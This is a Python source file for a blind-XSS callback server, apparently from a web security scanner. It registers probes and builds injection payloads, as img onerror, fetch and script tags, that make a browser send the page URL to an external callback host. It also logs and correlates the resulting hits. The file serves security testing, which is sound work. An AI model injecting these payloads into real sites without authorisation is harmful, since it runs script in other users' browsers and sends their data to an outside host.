"""Out-of-band callback server for blind/stored XSS detection.

When a probe executes on ANY page — even one the scanner isn't watching — it sends
a request to this callback server with the probe ID.  The server correlates callbacks
to the original injection point, confirming blind XSS.

Usage::

    server = CallbackServer(host="your-vps.example.com", port=9090)
    server.start()

    probe_id = server.register_probe(
        target_url="https://app.example.com/profile",
        param="bio",
        injection_id="F-042",
    )
    payload = server.payload(probe_id)
    # Inject `payload` into the target …

    # Later — minutes, hours, or days:
    hits = server.get_hits(injection_id="F-042")
    server.stop()
"""
from __future__ import annotations

import json
import secrets
import threading
import time
from dataclasses import dataclass
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

# 1×1 transparent GIF — returned on callback so <img> tags complete silently.
_PIXEL = (
    b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff"
    b"\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,"
    b"\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
)


@dataclass
class _ProbeRecord:
    target_url: str
    param: str
    injection_id: str
    note: str
    created_at: float


@dataclass
class _HitRecord:
    probe_id: str
    injection_id: str
    target_url: str
    param: str
    origin: str
    referer: str
    remote_ip: str
    timestamp: float

    def to_dict(self) -> dict:
        return {
            "probe_id": self.probe_id,
            "injection_id": self.injection_id,
            "target_url": self.target_url,
            "param": self.param,
            "origin": self.origin,
            "referer": self.referer,
            "remote_ip": self.remote_ip,
            "timestamp": self.timestamp,
        }


class _Handler(BaseHTTPRequestHandler):
    """Routes: /c/<id>  /status  /health"""

    server: "CallbackServer"  # type: ignore[assignment]

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/")

        if path.startswith("/c/"):
            self._handle_callback(path[3:], parsed.query)
        elif path == "/status":
            self._handle_status()
        elif path == "/health":
            self._reply(200, b"ok", "text/plain")
        else:
            self._reply(404, b"not found", "text/plain")

    # --- routes -----------------------------------------------------------

    def _handle_callback(self, probe_id: str, query: str):
        qs = parse_qs(query)
        origin = qs.get("o", [""])[0]
        referer = self.headers.get("Referer", "")
        remote_ip = self.client_address[0]

        self.server.record_hit(probe_id, origin, referer, remote_ip)
        self._reply(200, _PIXEL, "image/gif")

    def _handle_status(self):
        data = json.dumps(
            {"probes": len(self.server._probes), "hits": [h.to_dict() for h in self.server._hits]},
            indent=2,
        )
        self._reply(200, data.encode(), "application/json")

    # --- helpers ----------------------------------------------------------

    def _reply(self, code: int, body: bytes, content_type: str):
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass  # silence request logging


class CallbackServer(ThreadingHTTPServer):
    """Self-hosted OOB callback server for blind XSS confirmation."""

    def __init__(self, host: str = "127.0.0.1", port: int = 9090):
        self._external_host = host
        self._port = port
        self._probes: dict[str, _ProbeRecord] = {}
        self._hits: list[_HitRecord] = []
        self._lock = threading.Lock()
        self._thread: threading.Thread | None = None
        super().__init__(("0.0.0.0", port), _Handler)

    # --- lifecycle --------------------------------------------------------

    def start(self):
        self._thread = threading.Thread(target=self.serve_forever, daemon=True)
        self._thread.start()

    def stop(self):
        self.shutdown()
        if self._thread:
            self._thread.join(timeout=5)
            self._thread = None

    # --- properties -------------------------------------------------------

    @property
    def callback_url(self) -> str:
        return f"http://{self._external_host}:{self._port}"

    # --- probe management -------------------------------------------------

    def register_probe(
        self,
        target_url: str,
        param: str,
        injection_id: str,
        note: str = "",
    ) -> str:
        probe_id = secrets.token_hex(8)
        with self._lock:
            self._probes[probe_id] = _ProbeRecord(
                target_url=target_url,
                param=param,
                injection_id=injection_id,
                note=note,
                created_at=time.time(),
            )
        return probe_id

    def payload(self, probe_id: str, style: str = "img") -> str:
        js_expr = f"new Image().src='{self.callback_url}/c/{probe_id}?o='+encodeURIComponent(location.href)"

        if style == "img":
            return f'<img src=x onerror="{js_expr}">'
        elif style == "fetch":
            fetch_expr = f"fetch('{self.callback_url}/c/{probe_id}?o='+encodeURIComponent(location.href))"
            return f'<img src=x onerror="{fetch_expr}">'
        elif style == "script":
            return f"<script>{js_expr}</script>"
        else:
            raise ValueError(f"unknown payload style: {style!r}")

    # --- hit recording (called by handler) --------------------------------

    def record_hit(self, probe_id: str, origin: str, referer: str, remote_ip: str):
        with self._lock:
            rec = self._probes.get(probe_id)
            self._hits.append(
                _HitRecord(
                    probe_id=probe_id,
                    injection_id=rec.injection_id if rec else "",
                    target_url=rec.target_url if rec else "",
                    param=rec.param if rec else "",
                    origin=origin,
                    referer=referer,
                    remote_ip=remote_ip,
                    timestamp=time.time(),
                )
            )

    # --- hit retrieval ----------------------------------------------------

    def get_hits(
        self, probe_id: str | None = None, injection_id: str | None = None
    ) -> list[dict]:
        with self._lock:
            out = list(self._hits)
        if probe_id:
            out = [h for h in out if h.probe_id == probe_id]
        if injection_id:
            out = [h for h in out if h.injection_id == injection_id]
        return [h.to_dict() for h in out]

    def has_callback(self, injection_id: str) -> bool:
        return any(h.injection_id == injection_id for h in self._hits)

    def wait_for_callback(self, injection_id: str, timeout: float = 300) -> bool:
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.has_callback(injection_id):
                return True
            time.sleep(0.5)
        return False
